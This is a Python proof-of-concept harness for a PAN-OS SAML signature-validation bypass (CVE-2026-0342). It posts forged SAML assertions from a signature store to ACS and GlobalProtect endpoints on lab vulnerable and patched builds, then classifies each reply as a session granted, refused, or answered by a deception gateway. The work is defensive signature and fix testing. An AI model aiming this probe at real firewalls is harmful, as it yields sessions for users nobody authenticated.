#!/usr/bin/env python3
r"""PoC harness for CVE-2026-0342 - PAN-OS authenticates a SAML response it never verifies.

What the exploit *is*, and how this harness knows
------------------------------------------------
Palo Alto Networks' advisory (CVE-2026-0342, CVSS 4.0 8.3, CWE-347 "Improper Signature Validation",
published 2026-12-09) says an unauthenticated attacker can exploit "a SAML response passed to an
authentication endpoint" of PAN-OS - GlobalProtect portal/gateway, the management interface, or
Captive Portal - and that repeated attempts end with the firewall rebooting into maintenance mode.
It names the endpoints' product areas but not one request string, and the interim vendor mitigation
is Threat IDs 510056/510059/510060, which are content signatures, i.e. request shapes.

So the request set is the store entry's own fixtures, generated from
`lab/panos-0342/gen_store_entry.py` and read back out of
`controller/signatures/signatures.yaml` - never a list invented here:

    POST /SAML20/SP/ACS            SAMLResponse=<base64 of a response the IdP key did not sign>
    GET  /SAML20/SP/ACS?SAMLRequest=...   the SP-initiated redirect binding, same assertion in the query
    GET  /saml/acs.esp             the Captive Portal ACS URL, same shape
    GET  /global-protect/prelogin.esp     the GP portal endpoint the advisory also names
    + every case spelling the four variants declare, because the vendor's own signatures are not case-exact

The *exploit* request is the first one: an assertion this lab's IdP key never signed, posted to the
ACS URL. The vulnerable build answers it `200 auth-status=authenticated@total=612` - the portal's own
success line, quoted from the exploit reports - which is the whole severity of a CWE-347
authentication bypass: a session for a user nobody authenticated. The fixed build answers the same
bytes `400 SAMLResponse is invalid` while still serving the signed assertion it does recognise, which
is what makes the 400 a fix rather than a dead container.

What this script proves, and how
--------------------------------
`check` sends every fixture the entry declares to one target and prints a row per fixture - method,
target, status, byte count, body sha256, variant, and an **answer class**, because "200" alone does
not say who answered or why:

    saml-authenticated@total=612
        the appliance handed out a session; the body *is* the effect, quoted rather than described.
    saml-invalid(SAMLResponse is invalid)
        the patched build refusing an assertion its IdP key did not sign.
    gateway-inline(<profile>)
        our control answered from a deception profile, so the appliance never saw the request. Counted
        as the control answering, never as the exploit working.
    app-page(<title>) / app-xml(<sha>) / app-404 / app-redirect(<location>)
        the surface answering an ordinary request of its own - the GP config XML, the portal page, a
        missing file. These have to keep answering on both arms or the "vulnerability" could be a
        container that only answers its own routes.

and for a victim arm every row is checked against the answer the *generated* spec says that request
gets (`lab/panos-0342/app/expected-answers.json`, rebuilt from the store by build-vhost.py); a row
that disagrees prints `EXPECTED <...>`. That is the difference between measuring the entry and
measuring a server that happens to be running: the expectation comes from the store, not from the
server's reply. (lab/dotnet-142748's friction-97 is the precedent - a check that exited 0 having
compared nothing.)

`exploit` prints the verdict string `bin/exploit-regress.py` reads back. The vote is restricted to the
`SAMLResponse` values an attacker can produce *without* the IdP private key - the three forged
fixtures - and `verdict()` says so in the sentence it prints:

    EXPLOITED          every forged response was answered with a session
    NOT-VULNERABLE     every forged response was refused, which is what the fix does
    CONTROL-ANSWERED   the gateway answered them, so the appliance never saw them
    PARTIAL / INCONCLUSIVE otherwise, with the per-fixture breakdown

The signed fixtures are reported next to the verdict as the negative control (the patched arm must
still accept them), and every other variant's fixtures are sent and printed so nothing the ledger
claims is missing from the measurement while the vote is not diluted by requests that cannot
discriminate. Same discipline as `lab/dotnet-142748/poc.py`, which votes on one variant and reports
the rest.

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8128 --arm vuln              [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8128 --arm vuln              [--out FILE]
    ./poc.py check   --target http://10.20.0.226:8129 --arm patched            [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8129 --arm patched            [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8810 --arm with --host-header 10.20.0.226:8128

`--host-header` is what lets the same set run through a shared listener (the way
`lab/f5-145717/poc.py` and `lab/dotnet-142748/poc.py` do it). `lab/panos-0342/gw-ab.py` is the driver
that runs the four victim matrices plus the two gateway arms into one run directory.
"""

import argparse
import hashlib
import http.client
import importlib.util
import json
import os
import re
import socket
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
HERE = os.path.dirname(os.path.abspath(__file__))
CVE = "CVE-2026-0342"

# The variant whose fixtures the two victims answer differently, so it is the one that votes. Every
# other variant's fixtures are sent and reported, but a `uri_regex` fixture is answered the same by
# both twins (the fix changed the signature check, not the routing table), so counting them in the
# verdict would turn a clean pair of runs into a meaningless "PARTIAL".
VOTE_VARIANT = "saml_response_body"
# Where a body-only fixture is sent. lab/dotnet-142748/poc.py posts its body fixtures to a URI no URI
# variant claims, so only the body can fire the rule; this entry's SAML bodies have to go where the
# appliance actually consumes them - the ACS endpoint - because a response posted to `/` is not an
# exploit request, it is a form post to a page (build-vhost.routes_for only attaches SAML answers to
# routes of kind `acs`). The entry's tier-1 uri_regex matches that path too, so a `with` run is inline
# for both reasons and the A/B report says which rows were which.
CONTROL_URL = "/"          # the benign control, and where a header-only fixture would go

AUTH_BODY = re.compile(rb"auth-status=(\w+)@total=(\d+)")
TITLE = re.compile(rb"<title>([^<]{1,120})</title>", re.I)
INVALID_BODY = b"SAMLResponse is invalid"


def _build_vhost():
    """Import lab/panos-0342/build-vhost.py, which has a hyphen in its name.

    The vhost builder owns the store entry and the arm specs, and the *app runs from those specs*: a
    harness that recomputed the answers itself would be testing its own arithmetic instead of the
    entry (the failure mode lab/dotnet-142748/poc.py documents as a check that compared nothing). So
    the expectations are read from the same generated artefact the container serves, and the request
    list from the same store entry the signature is published from.
    """
    spec = importlib.util.spec_from_file_location("ff_panos_build_vhost",
                                                  os.path.join(HERE, "build-vhost.py"))
    module = importlib.util.module_from_spec(spec)
    sys.modules["ff_panos_build_vhost"] = module
    spec.loader.exec_module(module)
    return module


BUILD_VHOST = _build_vhost()


def acs_target(entry):
    """The ACS path the entry's tier-1 variant declares first - where a SAML body is consumed.

    Derived from the store rather than hardcoded, so the probe list cannot drift from the entry the
    signature is published from (the failure lab/dotnet-142748 records as a check that compared
    nothing).
    """
    for variant in entry.get("variants", []) or []:
        if "saml" in variant.get("name", "") and "uri_regex" in (variant.get("match") or {}):
            for uri in variant.get("tests", {}).get("positive", []) or []:
                if "?" not in uri:
                    return uri
    sys.exit("%s: no SAML ACS path among the uri_regex fixtures" % CVE)


def store_probes(path=STORE, cve=CVE):
    """Every fixture the entry declares, as probe specs: variant, group, method, target, body, cookie.

    The store is the only source, read the way `lab/dotnet-142748/poc.py` reads it: a `uri_regex`
    variant's fixtures are request targets, sent once per method the match declares (this entry
    declares `[GET, POST]` on its URI variants because the appliance answers both - the SAML redirect
    binding arrives as a GET with the assertion in the query string and the POST binding as a POST,
    and the vendor's own threat signatures cover both); a `body_marker` variant's fixtures are POST
    bodies sent to `CONTROL_URL`; a `header` variant's are header values. An unknown match kind exits
    instead of silently sending nothing, which is how a fixture added to the entry becomes a probe in
    the next run rather than a silently untested claim.
    """
    entry = BUILD_VHOST.store_entry(path, cve)
    probes = []
    for variant in entry.get("variants", []) or []:
        match, tests = variant.get("match", {}) or {}, variant.get("tests", {}) or {}
        if "uri_regex" in match:
            methods = match.get("method") or ["GET"]
            methods = methods if isinstance(methods, list) else [str(methods)]
            for group in ("positive", "negative"):
                for fixture in tests.get(group, []) or []:
                    for method in methods:
                        probes.append({"variant": variant["name"], "group": group,
                                       "method": method, "target": fixture, "body": None,
                                       "cookie": None})
        elif "body_marker" in match:
            body_target = acs_target(entry)
            for group in ("positive", "negative"):
                for fixture in tests.get(group, []) or []:
                    probes.append({"variant": variant["name"], "group": group, "method": "POST",
                                   "target": body_target, "body": fixture, "cookie": None})
        elif "header" in match:
            header = match["header"]
            if header.lower() != "cookie":
                sys.exit("%s: variant %s matches on %r, which this harness cannot send"
                         % (cve, variant["name"], header))
            for group in ("header_positive", "header_negative"):
                for fixture in tests.get(group, []) or []:
                    probes.append({"variant": variant["name"],
                                   "group": "positive" if group.endswith("positive") else "negative",
                                   "method": "GET", "target": CONTROL_URL, "body": None,
                                   "cookie": fixture, "header": header})
        else:
            sys.exit("%s: variant %s has a match kind this harness does not implement: %s"
                     % (cve, variant["name"], sorted(match)))
    if not probes:
        sys.exit("%s has no fixtures in %s" % (cve, path))
    return probes


def expected_answers(arm):
    """(method, path, body) -> {status, page} the generated spec says the arm gives, for a victim arm.

    Empty for the gateway arms: what the gateway answers *is* the evidence, and an expectation for it
    would be a prediction, not a measurement.
    """
    if arm not in ("vuln", "patched"):
        return {}
    entry = BUILD_VHOST.store_entry()
    spec = BUILD_VHOST.render_arm(arm, entry)
    table = {}
    for path, route in spec["routes"].items():
        for answer in route.get("answers", []):
            request = dict(answer["request"])
            request.setdefault("path", path)
            table[(request["method"], request.get("path", path), request.get("body_ref"),
                   request.get("query"))] = answer["response"]
    return table


def classify(body, status, headers, target):
    """One label for the reply that says what answered and why - the row's real evidence.

    Order matters. Our own gateway's answer is checked first, because on a `with` run every matched
    request gets it and it must never be read as the appliance having answered; then the two SAML
    answers, which are the effect and the fix; then the surface's ordinary content.
    """
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    auth = AUTH_BODY.search(body)
    if auth:
        # The appliance's own success line. Quoted, not summarised: `auth-status=authenticated` is what
        # a GlobalProtect client reads to decide it is logged in, so seeing it for a forged assertion is
        # the bypass, not a description of it.
        return "saml-%s@total=%s" % (auth.group(1).decode(), auth.group(2).decode())
    if status == 400 and body.strip() == INVALID_BODY:
        return "saml-invalid(%s)" % INVALID_BODY.decode()
    if status == 404:
        return "app-404"
    if status in (301, 302, 303, 307, 308):
        return "app-redirect(%s)" % lowered.get("location", "")
    content_type = lowered.get("content-type", "").split(";")[0].strip()
    if "text/html" in content_type:
        title = TITLE.search(body)
        if title:
            return "app-page(%s)" % title.group(1).decode("utf-8", "replace")
    if content_type:
        # Any other artefact the surface serves (the GP config XML, the SP metadata): named by its type
        # so the transcript never reports an ordinary file as `other(...)` and a reviewer has to open
        # the body to learn what it was.
        return "app-file(%s,%s)" % (content_type, hashlib.sha256(body).hexdigest()[:16])
    return "other(%d,no-content-type)" % status


def probe(base, target, method="GET", host_header=None, body=None, cookie=None, source=None):
    """Send one request and return status, raw body, every header and the sha256 of the body.

    `source` binds the socket to a loopback address so each probe can come from its own source
    address: the gateway quarantines a *source*, so reusing one address makes the 13th matched request
    look different from the 1st for a reason that has nothing to do with the signature
    (friction-25, quoted in lab/dotnet-142748/poc.py). The victim answers the same either way, so one
    call works direct and through the gateway.
    """
    scheme, _, rest = base.partition("://")
    authority = rest or host_header or "localhost"
    port = int(authority.rsplit(":", 1)[1]) if ":" in authority else (443 if scheme == "https" else 80)
    client = http.client.HTTPSConnection(authority, timeout=10) if scheme == "https" else \
        http.client.HTTPConnection(authority, timeout=10)
    if source:
        bind = source if isinstance(source, tuple) else (source, 0)
        client.sock = socket.create_connection((authority.split(":")[0], port), 10, bind)
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                             "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
    if host_header:
        headers["Host"] = host_header
    if cookie:
        headers["Cookie"] = cookie
    if body is not None and method == "POST":
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        client.request(method, target, body if body is not None else "", headers)
        response = client.getresponse()
        raw = response.read()
        result = {"status": response.status, "body": raw, "bytes": len(raw),
                  "sha256": hashlib.sha256(raw).hexdigest(),
                  "headers": {k: v for k, v in response.getheaders()}}
    finally:
        client.close()
    result["class"] = classify(result["body"], result["status"], result["headers"], target)
    return result


def run(target, arm, host_header=None, source_start=1):
    """Send every declared fixture to one target, each from a fresh source, and return the rows."""
    base = target if "://" in target else "http://%s" % target
    authority = base.split("://", 1)[1]
    expected = expected_answers(arm)
    entry = BUILD_VHOST.store_entry()
    fixtures = BUILD_VHOST.saml_fixtures(entry)
    rows = []
    for index, spec in enumerate(store_probes()):
        source = None
        if authority.startswith("127."):
            # The victim answers identically from any source; the binding exists for the gateway arm,
            # where a quarantine on one row would otherwise change another row's answer.
            source = "127.%d.%d" % ((source_start + index) // 254 + 1, (source_start + index) % 254 + 1)
        row = dict(probe(base, spec["target"], spec["method"], host_header, spec["body"],
                         spec["cookie"], source))
        row.update({"variant": spec["variant"], "group": spec["group"], "method": spec["method"],
                    "target": spec["target"],
                    "fixture": fixture_ref(spec, fixtures)})
        want = expected.get((spec["method"], spec["target"].split("?")[0], row["fixture"],
                             query_of(spec)))
        row["expected"] = None if want is None else "%d %s" % (want["status"], want["page"])
        rows.append(row)
    control = dict(probe(base, "/", "GET", host_header))
    control.update({"variant": "benign_control", "group": "control", "method": "GET", "target": "/",
                    "fixture": None, "expected": None})
    rows.append(control)
    return rows


def query_of(spec):
    """The query string of a declared fixture, which is how a GET fixture carries its assertion."""
    return spec["target"].split("?", 1)[1] if "?" in spec["target"] else None


def fixture_ref(spec, fixtures):
    """The slug of the SAML body this probe carries (`signed_raw`, `forged_b64`, ...), or None.

    The store keeps the bodies, not the names, so the name is recovered by matching the body: the
    distinction the ledger needs is *signed* (the IdP key signed it, so the patched build accepts it)
    versus *forged* (nobody without the private key could have produced it, so accepting it is the
    bug). Without that, `saml_response_body`'s five positives vote as one undifferentiated class and
    the patched arm's two-accept-three-refuse answer reads as a PARTIAL.
    """
    if spec["body"] is None:
        return None
    for slug, body in fixtures.items():
        if body == spec["body"]:
            return slug
    return None


def verdict(rows):
    """The sentence `bin/exploit-regress.py` and the ledger both read back - and its own evidence.

    Only the three forged `SAMLResponse` fixtures vote, and the reason is part of the sentence: they
    are the requests an unauthenticated attacker can actually send, and the only ones the two victims
    answer differently. Everything else the entry declares is still sent, still measured against the
    generated spec, and still printed per variant, so nothing the ledger claims is missing from the
    measurement while the vote is not diluted by fixtures that cannot discriminate.
    """
    voting = [r for r in rows if r["variant"] == VOTE_VARIANT and r["group"] == "positive"
              and (r["fixture"] or "").startswith("forged")]
    if not voting:
        return "INCONCLUSIVE", "the entry declares no forged %s fixtures to vote on" % VOTE_VARIANT
    kinds = {}
    for row in voting:
        kinds[row["class"]] = kinds.get(row["class"], 0) + 1
    names = sorted(kinds)
    if all(k.startswith("gateway-inline") for k in names):
        return "CONTROL-ANSWERED", ("%d/%d forged SAML responses were answered by the gateway's "
                                    "deception profile, so the appliance never saw them"
                                    % (len(voting), len(voting)))
    if all(k.startswith("saml-authenticated") for k in names):
        return "EXPLOITED", ("%d/%d forged SAML responses were answered %s - a GlobalProtect session "
                             "for a user the appliance never verified, which is the bypass the "
                             "advisory describes" % (len(voting), len(voting), ", ".join(names)))
    if all(k.startswith("saml-invalid") for k in names):
        return "NOT-VULNERABLE", ("%d/%d forged SAML responses were answered %s, which is what the "
                                  "fixed build writes once the signature is checked"
                                  % (len(voting), len(voting), ", ".join(names)))
    if len(names) == 1:
        return "INCONCLUSIVE", "%d/%d answered %s" % (len(voting), len(voting), names[0])
    return "PARTIAL", ", ".join("%s x%d" % (k, n) for k, n in sorted(kinds.items()))


def disclosure(row):
    """One line naming what the caller could read, so the transcript quotes rather than summarises."""
    expect = "" if row.get("expected") is None else "  want %s" % row["expected"]
    return "%-6s %-46s %3d %6dB %s  %s [%s]%s" % (
        row["method"], row["target"][:46], row["status"], row["bytes"], row["sha256"][:12],
        row["class"], row["variant"], expect)


def main(argv=None):
    parser = argparse.ArgumentParser(description="%s PoC harness" % CVE)
    parser.add_argument("mode", choices=("check", "exploit"),
                        help="check = the matrix; exploit adds the verdict string the ledger reads back")
    parser.add_argument("--target", required=True, help="http://host:port of a victim or a listener")
    parser.add_argument("--arm", required=True, choices=("vuln", "patched", "with", "without"),
                        help="which victim or gateway arm this run is against (names the output file)")
    parser.add_argument("--host-header", default=None, help="Host header to send when the target is a "
                        "shared listener (the entry's paths belong to one appliance)")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(list(sys.argv[1:] if argv is None else argv))

    rows = run(args.target, args.arm, args.host_header)
    sent = ["Host: %s" % args.host_header] if args.host_header else []
    lines = ["%s %s against %s (arm: %s)%s" % (
        CVE, args.mode.upper(), args.target, args.arm,
        " [%s]" % "; ".join(sent) if sent else ""), ""]
    for group in ("positive", "negative", "control"):
        lines.append("%s fixtures" % group)
        lines.extend("  %s" % disclosure(r) for r in rows if r["group"] == group)
        lines.append("")

    if args.mode == "exploit":
        state, detail = verdict(rows)
        lines.append("verdict: %s (%s)" % (state, detail))
        lines.append("every variant's answers, in one line each:")
        by_variant = {}
        for row in rows:
            by_variant.setdefault(row["variant"], []).append(row["class"])
        lines.extend("  %-26s %s" % (name, ", ".join(sorted(set(classes))))
                     for name, classes in sorted(by_variant.items()))
        signed = [r for r in rows if (r["fixture"] or "").startswith("signed")]
        lines.append("negative control - the assertions the lab IdP key really signed, which the "
                     "patched build must still accept: %s"
                     % (", ".join(sorted({r["class"] for r in signed})) or "none in this run"))
        lines.append("rows whose answer differs from the generated spec: %s"
                     % (", ".join("%s %s (%s, want %s)" % (r["method"], r["target"][:40],
                                                           r["status"], r["expected"])
                                  for r in rows if spec_mismatch(r)) or "none"))
        lines.append("fingerprint: sha256(%s)" % fingerprint(rows))
        lines.append("")

    text = "\n".join(lines)
    print(text)
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(text + "\n")
    return 0


def spec_mismatch(row):
    """True when a victim's answer is not the one the generated spec predicts for that request.

    Only the status is compared: the spec names a page, `classify()` names what the body actually
    contains, and the two vocabularies meet only for the SAML answers - comparing the page name would
    flag every ordinary page as a mismatch for the wrong reason. A gateway answer is never a mismatch
    of the victim's, so the gateway arms carry no expectations at all (see `expected_answers`).
    """
    want = row.get("expected")
    if not want or row["class"].startswith("gateway-inline"):
        return False
    return str(row["status"]) != str(want.split(" ")[0])


def fingerprint(rows):
    """A hash over the measured rows, so two transcripts can be compared without diffing prose."""
    canon = json.dumps([[r["method"], r["target"], r["status"], r["bytes"], r["sha256"], r["class"],
                         r["variant"], r["group"]] for r in rows], separators=(",", ":"))
    return hashlib.sha256(canon.encode("utf-8")).hexdigest()[:16]


if __name__ == "__main__":
    sys.exit(main())
